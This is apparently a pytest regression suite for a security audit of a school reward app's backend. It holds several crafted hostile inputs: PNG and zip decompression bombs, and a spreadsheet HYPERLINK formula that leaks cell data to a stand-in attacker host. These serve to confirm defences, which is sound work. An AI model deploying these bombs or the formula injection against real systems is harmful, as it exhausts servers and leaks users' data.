"""Проверка безопасности 09.12.2026: что закрыто и что не должно было сломаться.

Каждый тест — одна находка проверки (план в docs/SECURITY-AUDIT-2026-12-09.md).
"""
import io
import zipfile

try:
    import resource
except ImportError:      # Windows: модуля нет — пиковую память не меряем, остальные проверки тестов остаются
    resource = None

from PIL import Image

from backend import excel, images
from conftest import jpeg_bytes, load_db, student_record


def _png_bomb(side: int = 13000) -> bytes:
    """PNG в два десятка КБ, который в памяти занял бы больше полугигабайта."""
    buffer = io.BytesIO()
    Image.new("1", (side, side), 0).save(buffer, "PNG")
    return buffer.getvalue()


def _rss_mb() -> float:
    if resource is None:
        return 0.0
    return resource.getrusage(resource.RUSAGE_SELF).ru_maxrss / 1024


# ── Картинки ─────────────────────────────────────────────────────────────────

def test_image_bomb_rejected_before_decoding(client, student_headers):
    bomb = _png_bomb()
    assert len(bomb) < 100_000
    before = _rss_mb()
    r = client.post("/api/me/photo", files={"file": ("me.png", bomb, "image/png")}, headers=student_headers())
    assert r.status_code == 413
    assert "слишком большая" in r.json()["detail"]
    assert _rss_mb() - before < 100          # раньше: +650 МБ
    assert student_record(101)["avatar"]["type"] != "photo"


def test_other_decoders_not_reachable(client, student_headers):
    buffer = io.BytesIO()
    Image.new("RGB", (40, 40), (10, 20, 30)).save(buffer, "TIFF")
    r = client.post("/api/me/photo", files={"file": ("me.tif", buffer.getvalue(), "image/tiff")},
                    headers=student_headers())
    assert r.status_code == 400
    assert "JPG, PNG или WEBP" in r.json()["detail"]


def test_big_phone_photo_still_accepted(client, student_headers):
    """Снимок 4000×3000 читается уменьшенным и превращается в квадрат 320 px, как раньше."""
    r = client.post("/api/me/photo", files={"file": ("me.jpg", jpeg_bytes((4000, 3000)), "image/jpeg")},
                    headers=student_headers())
    assert r.status_code == 200, r.text
    path = images.upload_path(r.json()["avatar_url"])
    with Image.open(path) as saved:
        assert saved.size == (320, 320)


def test_photo_uploads_limited_per_person(client, student_headers):
    headers = student_headers()
    for _ in range(20):
        r = client.post("/api/me/photo", files={"file": ("me.jpg", jpeg_bytes(), "image/jpeg")}, headers=headers)
        assert r.status_code == 200, r.text
    r = client.post("/api/me/photo", files={"file": ("me.jpg", jpeg_bytes(), "image/jpeg")}, headers=headers)
    assert r.status_code == 429
    assert "Retry-After" in r.headers


def test_staff_and_prize_photos_checked_too(teacher):
    bomb = _png_bomb()
    r = teacher.post("/api/auth/teacher/photo", files={"file": ("me.png", bomb, "image/png")})
    assert r.status_code == 413
    prize = teacher.get("/api/state").json()["prizes"][0]["id"]
    r = teacher.post(f"/api/prizes/{prize}/photo", files={"file": ("p.png", bomb, "image/png")})
    assert r.status_code == 413
    r = teacher.post(f"/api/prizes/{prize}/photo", files={"file": ("p.jpg", jpeg_bytes((1600, 1200)), "image/jpeg")})
    assert r.status_code == 200, r.text


# ── Excel ────────────────────────────────────────────────────────────────────

def _xlsx_with_sheet(sheet_xml: str) -> bytes:
    """Настоящая книга, у которой лист подменён на присланный."""
    template = zipfile.ZipFile(io.BytesIO(excel.build_template()))
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as archive:
        for item in template.infolist():
            data = template.read(item.filename)
            if item.filename == "xl/worksheets/sheet1.xml":
                data = sheet_xml.encode()
            archive.writestr(item, data)
    return out.getvalue()


def test_excel_declared_width_ignored():
    """Ширина листа из самого файла (до 16 384 колонок) больше не раздувает каждую строку."""
    rows = "".join(f'<row r="{n}"><c r="B{n}" t="inlineStr"><is><t>Ученик {n}</t></is></c></row>'
                   for n in range(1, 401))
    sheet = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
             '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">'
             f'<dimension ref="A1:XFD400"/><sheetData>{rows}</sheetData></worksheet>')
    data = _xlsx_with_sheet(sheet)
    assert len(data) < 50_000
    before = _rss_mb()
    parsed, _, _ = excel.parse_upload(data)
    assert len(parsed) == 400
    assert _rss_mb() - before < 60          # раньше: ~50 МБ на каждые 400 строк


def test_excel_zip_bomb_rejected():
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("[Content_Types].xml", "<Types/>")
        archive.writestr("xl/sharedStrings.xml", "<sst>" + " " * (excel.EXCEL_MAX_UNPACKED + 1) + "</sst>")
    data = out.getvalue()
    assert len(data) < excel.EXCEL_MAX_BYTES
    try:
        excel.parse_upload(data)
    except excel.ExcelError as exc:
        assert "слишком большой" in str(exc)
    else:
        raise AssertionError("файл-бомба прошёл")


# ── Блокировка входа ─────────────────────────────────────────────────────────

from fastapi.testclient import TestClient  # noqa: E402

from backend.main import app  # noqa: E402
from conftest import ADMIN_LOGIN, ADMIN_PASSWORD, STUDENT_PASSWORD  # noqa: E402


def _lock_out(login: str, path: str = "/api/auth/teacher"):
    stranger = TestClient(app)
    for _ in range(8):
        r = stranger.post(path, json={"login": login, "password": "wrong-password"})
        assert r.status_code == 401
    r = stranger.post(path, json={"login": login, "password": "wrong-password"})
    assert r.status_code == 429


def test_stranger_cannot_lock_owner_out():
    owner = TestClient(app)
    assert owner.post("/api/auth/teacher", json={"login": ADMIN_LOGIN, "password": ADMIN_PASSWORD}).status_code == 200
    assert owner.cookies.get("zv_device")
    _lock_out(ADMIN_LOGIN)
    # Чужой — по-прежнему заблокирован, даже с правильным паролем
    r = TestClient(app).post("/api/auth/teacher", json={"login": ADMIN_LOGIN, "password": ADMIN_PASSWORD})
    assert r.status_code == 429
    # Хозяин со своего устройства входит
    r = owner.post("/api/auth/teacher", json={"login": ADMIN_LOGIN, "password": ADMIN_PASSWORD})
    assert r.status_code == 200, r.text


def test_known_device_has_its_own_limit():
    owner = TestClient(app)
    owner.post("/api/auth/teacher", json={"login": ADMIN_LOGIN, "password": ADMIN_PASSWORD})
    for _ in range(8):
        assert owner.post("/api/auth/teacher", json={"login": ADMIN_LOGIN, "password": "nope"}).status_code == 401
    # Устройство исчерпало свои попытки — дальше как незнакомое; общий счётчик логина ещё чист
    assert owner.post("/api/auth/teacher", json={"login": ADMIN_LOGIN, "password": "nope"}).status_code == 401


def test_device_mark_is_not_a_session_and_not_for_other_logins(teacher):
    owner = TestClient(app)
    owner.post("/api/auth/teacher", json={"login": ADMIN_LOGIN, "password": ADMIN_PASSWORD})
    mark = owner.cookies.get("zv_device")
    # Метка вместо сессии — не пускает
    r = TestClient(app, cookies={"teacher_session": mark}).get("/api/state")
    assert r.status_code == 401
    r = TestClient(app).get("/api/me", headers={"Authorization": f"Bearer {mark}"})
    assert r.status_code in (401, 403)
    # Метка чужого логина не снимает блокировку
    _lock_out("teacher")
    r = TestClient(app, cookies={"zv_device": mark}).post(
        "/api/auth/teacher", json={"login": "teacher", "password": "x"})
    assert r.status_code == 429


def test_student_owner_not_locked_out(student_headers):
    student_headers()          # ставит известный пароль
    login = student_record(101)["login"]
    owner = TestClient(app)
    assert owner.post("/api/auth/student", json={"login": login, "password": STUDENT_PASSWORD}).status_code == 200
    _lock_out(login, "/api/auth/student")
    r = owner.post("/api/auth/student", json={"login": login, "password": STUDENT_PASSWORD})
    assert r.status_code == 200, r.text


# ── Мелкое ───────────────────────────────────────────────────────────────────

import os  # noqa: E402
import subprocess  # noqa: E402
import sys  # noqa: E402
from pathlib import Path  # noqa: E402

import jwt  # noqa: E402
import pytest  # noqa: E402
from openpyxl import load_workbook  # noqa: E402

from backend import config, security  # noqa: E402
from backend.monitoring import logic as monitor_logic  # noqa: E402


def test_poll_export_question_text_is_not_a_formula():
    formula = '=HYPERLINK("https://evil.example/?"&B2,"click")'
    report = {"is_test": False, "results": [{"std": None, "text": formula, "answered": 0, "options": [], "texts": []}],
              "columns": [{"id": "q1", "std": None, "text": formula}], "rows": []}
    book = load_workbook(io.BytesIO(excel.build_monitoring_export(report)))
    cells = [book["Сводка"]["A2"], book["Ответы"]["E1"]]
    assert all(c.value == formula and c.data_type == "s" for c in cells)


def test_multi_answer_with_odd_items_is_refused_not_500():
    q = {"type": "multi", "required": True, "options": [{"id": "a", "text": "да"}]}
    for bad in ({"o": [{}]}, {"o": [["a"]]}, {"o": [1]}):
        with pytest.raises(monitor_logic.AnswerError):
            monitor_logic.validate_answer(q, bad)


def test_init_data_with_odd_hash_is_refused_not_500(client):
    for path in ("/api/auth/twa", "/api/auth/teacher/twa"):
        assert client.post(path, json={"init_data": "hash=é&x=1"}).status_code == 401


def test_preview_link_lives_two_hours(teacher):
    token = teacher.post("/api/auth/preview?student_id=101").json()["token"]
    payload = jwt.decode(token, config.JWT_SECRET, algorithms=["HS256"])
    assert payload["exp"] - payload["iat"] == security.PREVIEW_SECONDS == 2 * 3600


def test_dev_login_ignored_on_https_site(tmp_path):
    root = Path(__file__).resolve().parent.parent
    env = {**os.environ, "DATA_DIR": str(tmp_path), "BASE_URL": "https://stars.example", "DEV_LOGIN": "1",
           "TEACHER_PASSWORD": "long-teacher-pass"}
    out = subprocess.run([sys.executable, "-c", "from backend import config; print(config.DEV_LOGIN)"],
                         cwd=root, env=env, capture_output=True, text=True, check=True).stdout.strip()
    assert out == "False"
    env["BASE_URL"] = "http://localhost:8000"
    out = subprocess.run([sys.executable, "-c", "from backend import config; print(config.DEV_LOGIN)"],
                         cwd=root, env=env, capture_output=True, text=True, check=True).stdout.strip()
    assert out == "True"


def test_poll_joins_from_one_address_limited(teacher):
    from backend import ratelimit
    code = teacher.get("/api/monitoring/link?school_id=1").json()["code"]
    teacher.post("/api/monitoring/runs", json={"school_id": 1, "set_key": "pulse", "class_ids": [1], "minutes": 5})
    kid = TestClient(app)
    for n in range(ratelimit.LIMITS["m-join"]):
        r = kid.post(f"/api/m/{code}/join", json={"last_name": "Гость", "first_name": f"Номер{n}", "class_id": 1})
        assert r.status_code == 200, r.text
    r = kid.post(f"/api/m/{code}/join", json={"last_name": "Гость", "first_name": "Лишний", "class_id": 1})
    assert r.status_code == 429


def test_poll_page_counts_unknown_links(client):
    from backend import ratelimit
    for _ in range(ratelimit.LIMITS.get("m-link", ratelimit.MAX_FAILURES)):
        client.get("/m/zzzzz")
    assert ratelimit.retry_after("m-link", "testclient") > 0


def test_staff_password_at_least_8(teacher):
    r = teacher.post("/api/auth/teacher/password", json={"current": ADMIN_PASSWORD, "new": "short77"})
    assert r.status_code == 400 and "8 символов" in r.json()["detail"]


def test_current_password_guessing_slowed(teacher):
    for _ in range(8):
        r = teacher.post("/api/auth/teacher/password", json={"current": "wrong", "new": "long-enough-1"})
        assert r.status_code == 400
    r = teacher.post("/api/auth/teacher/password", json={"current": ADMIN_PASSWORD, "new": "long-enough-1"})
    assert r.status_code == 429


def test_backup_script_keeps_archives_private():
    script = (Path(__file__).resolve().parent.parent / "deploy" / "backup.sh").read_text()
    assert "umask 077" in script and 'chmod 700 "$BACKUP_DIR"' in script


# ── Правила звёзд (решения владельца 09.12.2026) ─────────────────────────────

from datetime import date as _date, timedelta  # noqa: E402

from backend import db  # noqa: E402


def test_lesson_date_window(teacher, monkeypatch):
    monkeypatch.setattr(config, "LESSON_DAYS_BACK", 30)
    monkeypatch.setattr(config, "LESSON_DAYS_AHEAD", 7)
    today = _date.fromisoformat(db.today())

    def lesson(day):
        return teacher.post("/api/lessons/complete", json={"class_id": 1, "date": day.isoformat(),
                                                            "awards": [{"student_id": 101, "stars": 1}]})
    for ok in (today, today - timedelta(days=30), today + timedelta(days=7)):
        assert lesson(ok).status_code == 200, ok
    r = lesson(today - timedelta(days=31))
    assert r.status_code == 400 and "30 дней" in r.json()["detail"]
    r = lesson(today + timedelta(days=8))
    assert r.status_code == 400 and "7 дней" in r.json()["detail"]
    assert student_record(101)["total_stars"] == 34 + 3


def test_new_student_starts_from_zero(teacher):
    r = teacher.post("/api/students", json={"class_id": 1, "name": "Богатый Новичок", "total_stars": 100_000})
    assert r.status_code == 200
    s = student_record(r.json()["student"]["id"])
    assert s["total_stars"] == 0 and s["history"] == []
    r = teacher.post("/api/students/bulk", json=[{"school_id": 1, "class_name": "5-А", "name": "Ещё Один",
                                                  "total_stars": 500}])
    assert r.json() == {"ok": True, "added": 1, "stars_ignored": 1}
    assert next(x for x in load_db()["students"] if x["name"] == "Ещё Один")["total_stars"] == 0
